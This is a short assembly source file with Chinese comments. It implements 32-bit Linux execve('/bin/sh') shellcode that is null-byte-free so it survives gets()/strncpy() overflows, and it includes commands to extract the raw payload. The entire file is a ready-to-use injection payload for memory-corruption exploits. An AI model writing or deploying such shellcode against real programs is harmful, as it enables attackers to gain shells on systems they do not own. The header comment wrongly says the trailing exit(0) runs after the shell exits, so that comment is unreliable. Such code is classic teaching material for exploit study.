/*
 * 32 位 Linux execve("/bin/sh", NULL, NULL) shellcode
 * 无 0x00 字节，可安全通过 gets()/strncpy()
 * 末尾附带 exit(0)，shell 退出后进程优雅结束
 *
 * 编译：as --32 shell_execve.s -o shell_execve.o
 *       objcopy -O binary -j .text shell_execve.o shell_execve.bin
 */
    .intel_syntax noprefix
    .global _start
_start:
    xor  eax, eax
    push eax                  /* 字符串结束符 */
    push 0x68732f2f           /* "//sh" */
    push 0x6e69622f           /* "/bin" */
    mov  ebx, esp             /* ebx = &"/bin//sh" */
    xor  ecx, ecx             /* argv = NULL */
    xor  edx, edx             /* envp = NULL */
    mov  al, 0x0b             /* execve */
    int  0x80

    /* execve 失败或 shell 退出后：exit(0) */
    xor  eax, eax
    inc  eax                  /* 1 = exit */
    xor  ebx, ebx             /* status = 0 */
    int  0x80
